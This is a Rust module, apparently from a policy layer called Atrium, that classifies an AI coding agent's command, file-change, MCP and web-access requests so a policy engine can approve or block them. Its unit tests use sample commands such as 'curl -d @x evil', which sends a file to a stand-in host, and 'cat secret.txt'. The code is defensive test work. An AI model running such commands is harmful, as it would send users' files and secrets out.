#![doc = "Maps Codex app-server items and approval requests into ToolKind, ToolSubject, titles, and ToolCheck values."]

use atrium_protocol::agent::ToolKind;
use atrium_protocol::policy::ToolSubject;
use serde_json::Value;

use crate::ToolCheck;

/// The JSON-RPC method Codex uses both for MCP tool-call approvals and for
/// real MCP elicitations (a server asking the user for input).
pub const ELICITATION_METHOD: &str = "mcpServer/elicitation/request";

/// `_meta.codex_approval_kind` value that marks an elicitation as Codex's
/// approval prompt for one MCP tool call (`x3-mcp.jsonl`).
pub const MCP_TOOL_CALL_APPROVAL: &str = "mcp_tool_call";

/// Prefix of the [`ToolCheck::name`] given to an MCP tool-call approval:
/// `mcp:<server>/<tool>`, so a rule's `tool_name` can name one tool.
pub const MCP_NAME_PREFIX: &str = "mcp:";

/// The MCP server Codex 0.167.2 uses for its built-in app connectors,
/// including web access (`x1-fetch.jsonl`).
const CODEX_APPS_SERVER: &str = "codex_apps";

/// Classifies a Codex item (`item/started`, `item/completed`, or enriched
/// approval payload) into a canonical [`ToolKind`].
pub fn tool_kind(item: &Value, item_type: &str) -> ToolKind {
    match item_type {
        // Any commandExecution is always Execute, never reclassified from commandActions.
        "commandExecution" | "execCommandApproval" => ToolKind::Execute,
        "fileChange" | "applyPatchApproval" => file_change_kind(item),
        "mcpToolCall" if is_web_access(item) => ToolKind::Fetch,
        "mcpToolCall" | ELICITATION_METHOD => ToolKind::Mcp,
        name if name.starts_with(MCP_NAME_PREFIX) => ToolKind::Mcp,
        // Codex before 0.167 sent web access as a `webSearch` item.
        "webSearch" => ToolKind::Fetch,
        "collabAgentToolCall" => ToolKind::Other,
        "imageView" => ToolKind::Read,
        _ => ToolKind::Other,
    }
}

/// Whether an `mcpToolCall` item is Codex's built-in web access: Codex
/// 0.167.2 sends it on server `codex_apps` as `search_service.web_run`, with
/// no approval request (`x1-fetch.jsonl`).
pub fn is_web_access(item: &Value) -> bool {
    let server = str_field(item, &["/server", "/item/server"]);
    if server.as_deref() != Some(CODEX_APPS_SERVER) {
        return false;
    }
    let tool = str_field(item, &["/tool", "/item/tool"]);
    let connector = str_field(
        item,
        &["/appContext/connectorId", "/item/appContext/connectorId"],
    );
    tool.is_some_and(|t| t.starts_with("search_service."))
        || connector.as_deref() == Some("connector_openai_search_service")
}

/// The URL a web-access call opens, when it names exactly one `http(s)` URL.
fn web_access_url(item: &Value) -> Option<String> {
    let args = item
        .get("arguments")
        .or_else(|| item.pointer("/item/arguments"))?;
    let mut urls = Vec::new();
    for key in ["open", "click", "find"] {
        if let Some(arr) = args.get(key).and_then(Value::as_array) {
            for entry in arr {
                if let Some(r) = entry.get("ref_id").and_then(Value::as_str)
                    && (r.starts_with("https://") || r.starts_with("http://"))
                {
                    urls.push(r.to_owned());
                }
            }
        }
    }
    if urls.len() == 1 { urls.pop() } else { None }
}

/// For an `mcpServer/elicitation/request` that is Codex's approval prompt for
/// one MCP tool call, returns `(server, tool)` from `serverName` and
/// `_meta.tool_name`. Any other elicitation returns `None`: it is a real
/// request for user input, not a tool-call approval.
pub fn mcp_tool_approval(params: &Value) -> Option<(String, String)> {
    if params
        .pointer("/_meta/codex_approval_kind")
        .and_then(Value::as_str)
        != Some(MCP_TOOL_CALL_APPROVAL)
    {
        return None;
    }
    let server = str_field(params, &["/serverName"])?;
    let tool = str_field(params, &["/_meta/tool_name"])?;
    Some((server, tool))
}

/// Maps a Codex approval request to the [`ToolCheck::name`] Atrium uses for
/// it and the call id the request itself carries. `None` means the request
/// is not a tool-call approval (an unknown method, or an MCP elicitation that
/// asks the user for input).
pub fn approval_request(method: &str, params: &Value) -> Option<(String, Option<String>)> {
    let (name, id_field) = match method {
        "item/commandExecution/requestApproval" => ("commandExecution".to_owned(), "itemId"),
        "item/fileChange/requestApproval" => ("fileChange".to_owned(), "itemId"),
        "item/permissions/requestApproval" => {
            ("item/permissions/requestApproval".to_owned(), "itemId")
        }
        ELICITATION_METHOD => {
            let (server, tool) = mcp_tool_approval(params)?;
            // The request carries no item id (`x3-mcp.jsonl`); see `find_mcp_call`.
            (format!("{MCP_NAME_PREFIX}{server}/{tool}"), "itemId")
        }
        "execCommandApproval" => ("execCommandApproval".to_owned(), "callId"),
        "applyPatchApproval" => ("applyPatchApproval".to_owned(), "callId"),
        _ => return None,
    };
    let pointer = format!("/{id_field}");
    let call_id = str_field(params, &[pointer.as_str(), "/itemId"]);
    Some((name, call_id))
}

/// Ties an MCP tool-call approval to its `mcpToolCall` item. Codex 0.167.2
/// sends `item/started` for the call just before the approval, and the
/// approval carries no item id, only `serverName`, `_meta.tool_name` and
/// `_meta.tool_params` (`x3-mcp.jsonl`). Returns the id of the one in-progress
/// item with the same server, tool and arguments; `None` when there is no
/// such item or more than one.
pub fn find_mcp_call<'a>(
    params: &Value,
    items: impl IntoIterator<Item = (&'a String, &'a Value)>,
) -> Option<String> {
    let (server, tool) = mcp_tool_approval(params)?;
    let tool_params = params.pointer("/_meta/tool_params");
    let mut found: Option<String> = None;
    for (id, item) in items {
        if item.get("type").and_then(Value::as_str) != Some("mcpToolCall")
            || item.get("status").and_then(Value::as_str) != Some("inProgress")
            || item.get("server").and_then(Value::as_str) != Some(server.as_str())
            || item.get("tool").and_then(Value::as_str) != Some(tool.as_str())
        {
            continue;
        }
        if let Some(expected) = tool_params
            && item.get("arguments") != Some(expected)
        {
            continue;
        }
        if found.is_some() {
            return None;
        }
        found = Some(id.clone());
    }
    found
}

/// Classifies a `fileChange` item or approval payload as `Delete`, `Move`, or `Edit`.
pub fn file_change_kind(v: &Value) -> ToolKind {
    let Some(changes) = changes_array(v) else {
        return ToolKind::Edit;
    };
    if changes.is_empty() {
        return ToolKind::Edit;
    }
    let all_delete = changes
        .iter()
        .all(|c| change_kind_type(c).as_deref() == Some("delete"));
    if all_delete {
        return ToolKind::Delete;
    }
    let all_move = changes.iter().all(|c| {
        matches!(change_kind_type(c).as_deref(), Some("move" | "rename"))
            || c.pointer("/kind/move_path")
                .and_then(Value::as_str)
                .is_some_and(|s| !s.is_empty())
            || c.pointer("/kind/movePath")
                .and_then(Value::as_str)
                .is_some_and(|s| !s.is_empty())
    });
    if all_move {
        return ToolKind::Move;
    }
    ToolKind::Edit
}

/// Extracts all paths touched by a `fileChange` item or approval payload.
pub fn file_change_paths(v: &Value) -> Vec<String> {
    let mut paths = Vec::new();
    let Some(changes) = changes_array(v) else {
        return paths;
    };
    for change in changes {
        if let Some(p) = change.get("path").and_then(Value::as_str)
            && !p.is_empty()
        {
            paths.push(p.to_owned());
        }
        for ptr in [
            "/kind/move_path",
            "/kind/movePath",
            "/move_path",
            "/movePath",
        ] {
            if let Some(p) = change.pointer(ptr).and_then(Value::as_str)
                && !p.is_empty()
                && !paths.iter().any(|existing| existing == p)
            {
                paths.push(p.to_owned());
            }
        }
    }
    paths
}

/// `word` as one POSIX shell word: single-quoted, each `'` as `'"'"'` (a
/// double-quoted apostrophe between single-quoted parts), the form the
/// policy's lexer accepts; `'\''` is valid POSIX but its unquoted escape is
/// Unread there.
fn posix_quote(word: &str) -> String {
    format!("'{}'", word.replace('\'', "'\"'\"'"))
}

/// Extracts the command line string from a `commandExecution` item or approval payload.
pub fn extract_command_line(v: &Value) -> Option<String> {
    for val in [v.get("command"), v.pointer("/item/command")]
        .into_iter()
        .flatten()
    {
        if let Some(s) = val.as_str()
            && !s.is_empty()
        {
            return Some(s.to_owned());
        }
        if let Some(arr) = val.as_array() {
            // Fails closed: an empty array or any non-string element is no
            // command line (the subject is `Unknown`), and every element is
            // POSIX single-quoted so it stays one word when the line is split.
            let words: Option<Vec<String>> = arr
                .iter()
                .map(|word| word.as_str().map(posix_quote))
                .collect();
            return words.filter(|words| !words.is_empty()).map(|w| w.join(" "));
        }
    }
    None
}

/// Produces a concise human-readable title for a Codex item or approval request.
pub fn tool_title(item: &Value, item_type: &str) -> Option<String> {
    match item_type {
        "commandExecution" | "execCommandApproval" => extract_command_line(item),
        "fileChange" | "applyPatchApproval" => {
            let paths = file_change_paths(item);
            match paths.len() {
                0 => None,
                1..=3 => Some(paths.join(", ")),
                n => Some(format!("{}, +{}", paths[0], n - 1)),
            }
        }
        "mcpToolCall" => {
            let server = str_field(item, &["/server", "/item/server"]);
            let tool = str_field(item, &["/tool", "/item/tool"]);
            match (server, tool) {
                (Some(s), Some(t)) => Some(format!("mcp:{s}/{t}")),
                (None, Some(t)) => Some(t),
                (Some(s), None) => Some(format!("mcp:{s}")),
                (None, None) => None,
            }
        }
        name if name.starts_with(MCP_NAME_PREFIX) => Some(name.to_owned()),
        ELICITATION_METHOD => {
            str_field(item, &["/serverName", "/server"]).map(|s| format!("mcp:{s}/elicitation"))
        }
        "webSearch" => str_field(item, &["/query", "/url", "/item/query", "/item/url"]),
        "collabAgentToolCall" | "dynamicToolCall" => str_field(item, &["/tool", "/item/tool"]),
        "imageView" => str_field(item, &["/path", "/item/path"]),
        _ => None,
    }
}

/// Extracts the typed [`ToolSubject`] the policy engine evaluates.
///
/// Unrecognized or incomplete payloads return [`ToolSubject::Unknown`] so the
/// policy fails closed / asks rather than guessing.
pub fn tool_subject(name: &str, payload: &Value, fallback_cwd: &str) -> ToolSubject {
    match name {
        "commandExecution" | "execCommandApproval" => {
            let Some(line) = extract_command_line(payload) else {
                return ToolSubject::Unknown;
            };
            let cwd = str_field(payload, &["/cwd", "/item/cwd"])
                .or_else(|| (!fallback_cwd.is_empty()).then(|| fallback_cwd.to_owned()));
            ToolSubject::Command { line, cwd }
        }
        "fileChange" | "applyPatchApproval" => {
            let paths = file_change_paths(payload);
            if paths.is_empty() {
                ToolSubject::Unknown
            } else {
                ToolSubject::Paths {
                    paths,
                    glob: None,
                    recursive: false,
                }
            }
        }
        "imageView" => match str_field(payload, &["/path", "/item/path"]) {
            Some(path) => ToolSubject::Paths {
                paths: vec![path],
                glob: None,
                recursive: false,
            },
            None => ToolSubject::Unknown,
        },
        "mcpToolCall" if is_web_access(payload) => match web_access_url(payload) {
            Some(url) => ToolSubject::Fetch { url },
            None => ToolSubject::Unknown,
        },
        "mcpToolCall" => {
            let server = str_field(payload, &["/server", "/item/server"]);
            let tool = str_field(payload, &["/tool", "/item/tool"]);
            match (server, tool) {
                (Some(server), Some(tool)) => ToolSubject::Mcp { server, tool },
                _ => ToolSubject::Unknown,
            }
        }
        // An MCP tool-call approval: the subject comes from the request's own
        // fields, never from parsing the name (a tool name may contain '/').
        name if name.starts_with(MCP_NAME_PREFIX) => match mcp_tool_approval(payload) {
            Some((server, tool)) => ToolSubject::Mcp { server, tool },
            None => ToolSubject::Unknown,
        },
        "webSearch" => match str_field(payload, &["/url", "/item/url"]) {
            Some(url) => ToolSubject::Fetch { url },
            None => ToolSubject::Unknown,
        },
        "item/permissions/requestApproval" => {
            let mut paths = Vec::new();
            for ptr in [
                "/permissions/fileSystem/write",
                "/permissions/fileSystem/read",
            ] {
                if let Some(arr) = payload.pointer(ptr).and_then(Value::as_array) {
                    for v in arr {
                        if let Some(s) = v.as_str()
                            && !s.is_empty()
                        {
                            paths.push(s.to_owned());
                        }
                    }
                }
            }
            if paths.is_empty() {
                ToolSubject::Unknown
            } else {
                ToolSubject::Paths {
                    paths,
                    glob: None,
                    recursive: false,
                }
            }
        }
        _ => ToolSubject::Unknown,
    }
}

/// Builds a [`ToolCheck`] for a Codex approval request or tool call.
pub fn tool_check(
    call_id: Option<String>,
    name: String,
    payload: &Value,
    fallback_cwd: &str,
    turn: u32,
) -> ToolCheck {
    let kind = tool_kind(payload, &name);
    let title = tool_title(payload, &name);
    let subject = tool_subject(&name, payload, fallback_cwd);
    let kind = if matches!(subject, ToolSubject::Command { .. }) {
        ToolKind::Execute
    } else {
        kind
    };
    ToolCheck {
        call_id,
        name,
        kind,
        title,
        input: payload.clone(),
        subject,
        turn,
    }
}

fn changes_array(v: &Value) -> Option<&Vec<Value>> {
    v.get("changes")
        .or_else(|| v.pointer("/item/changes"))
        .and_then(Value::as_array)
}

fn change_kind_type(change: &Value) -> Option<String> {
    change
        .pointer("/kind/type")
        .or_else(|| change.get("kind"))
        .and_then(Value::as_str)
        .map(str::to_owned)
}

fn str_field(v: &Value, pointers: &[&str]) -> Option<String> {
    pointers
        .iter()
        .find_map(|p| v.pointer(p).and_then(Value::as_str))
        .filter(|s| !s.is_empty())
        .map(str::to_owned)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    /// M1 gate round 3, finding 9: an array `command` is POSIX-quoted per
    /// element, so a space or a quote inside one element stays one word.
    #[test]
    fn an_array_command_is_single_quoted_per_element() {
        let subject =
            |command: Value| tool_subject("commandExecution", &command_payload(command), "/w");
        fn command_payload(command: Value) -> Value {
            json!({ "command": command, "cwd": "/work" })
        }
        assert_eq!(
            subject(json!([
                "cat",
                "/home/u/Library/Application Support/Atrium/atrium.db"
            ])),
            ToolSubject::Command {
                line: "'cat' '/home/u/Library/Application Support/Atrium/atrium.db'".into(),
                cwd: Some("/work".into()),
            }
        );
        assert_eq!(
            subject(json!(["echo", "it's", ""])),
            ToolSubject::Command {
                line: "'echo' 'it'\"'\"'s' ''".into(),
                cwd: Some("/work".into()),
            }
        );
    }

    #[test]
    fn an_empty_or_non_string_array_command_is_unknown() {
        for command in [
            json!([]),
            json!(["cat", 1]),
            json!(["cat", null, "x"]),
            json!([["cat"]]),
            json!([{"a": "b"}]),
        ] {
            for payload in [
                json!({ "command": command }),
                json!({ "item": { "command": command } }),
            ] {
                assert_eq!(extract_command_line(&payload), None, "{payload}");
                assert_eq!(
                    tool_subject("commandExecution", &payload, "/w"),
                    ToolSubject::Unknown,
                    "{payload}"
                );
            }
        }
    }

    #[test]
    fn command_execution_with_read_action_is_always_execute_command() {
        let payload = json!({
            "itemId": "exec-1",
            "command": "/bin/zsh -lc 'cat secret.txt'",
            "cwd": "/work",
            "commandActions": [{"type": "read", "command": "cat secret.txt", "path": "/work/secret.txt"}]
        });
        let check = tool_check(
            Some("exec-1".into()),
            "commandExecution".into(),
            &payload,
            "/fallback",
            1,
        );
        assert_eq!(check.kind, ToolKind::Execute);
        assert_eq!(
            check.subject,
            ToolSubject::Command {
                line: "/bin/zsh -lc 'cat secret.txt'".into(),
                cwd: Some("/work".into()),
            }
        );
        assert_eq!(check.turn, 1);
    }

    #[test]
    fn file_change_extracts_paths_and_move_or_delete_kind() {
        let edit_payload = json!({
            "changes": [{"path": "/work/public.txt", "kind": {"type": "update", "move_path": null}}]
        });
        let check = tool_check(
            Some("c1".into()),
            "fileChange".into(),
            &edit_payload,
            "/work",
            2,
        );
        assert_eq!(check.kind, ToolKind::Edit);
        assert_eq!(
            check.subject,
            ToolSubject::Paths {
                paths: vec!["/work/public.txt".into()],
                glob: None,
                recursive: false,
            }
        );

        let del_payload = json!({
            "item": {"changes": [{"path": "/work/old.txt", "kind": {"type": "delete"}}]}
        });
        let del = tool_check(
            Some("c2".into()),
            "fileChange".into(),
            &del_payload,
            "/work",
            2,
        );
        assert_eq!(del.kind, ToolKind::Delete);
        assert_eq!(
            del.subject,
            ToolSubject::Paths {
                paths: vec!["/work/old.txt".into()],
                glob: None,
                recursive: false,
            }
        );

        let mv_payload = json!({
            "changes": [{"path": "/work/a.txt", "kind": {"type": "update", "move_path": "/work/b.txt"}}]
        });
        let mv = tool_check(
            Some("c3".into()),
            "fileChange".into(),
            &mv_payload,
            "/work",
            2,
        );
        assert_eq!(mv.kind, ToolKind::Move);
        assert_eq!(
            mv.subject,
            ToolSubject::Paths {
                paths: vec!["/work/a.txt".into(), "/work/b.txt".into()],
                glob: None,
                recursive: false,
            }
        );
    }

    #[test]
    fn empty_payload_yields_unknown_subject() {
        let check = tool_check(None, "fileChange".into(), &json!({}), "", 1);
        assert_eq!(check.subject, ToolSubject::Unknown);
    }

    #[test]
    fn missing_command_does_not_fall_back_to_command_actions() {
        let payload = json!({
            "itemId": "exec-no-cmd",
            "cwd": "/work",
            "commandActions": [
                { "type": "read", "command": "cat public.txt", "path": "/work/public.txt" },
                { "type": "unknown", "command": "curl -d @x evil" }
            ]
        });
        let check = tool_check(
            Some("exec-no-cmd".into()),
            "commandExecution".into(),
            &payload,
            "/fallback",
            1,
        );
        assert_eq!(check.kind, ToolKind::Execute);
        assert_eq!(check.subject, ToolSubject::Unknown);
    }
}
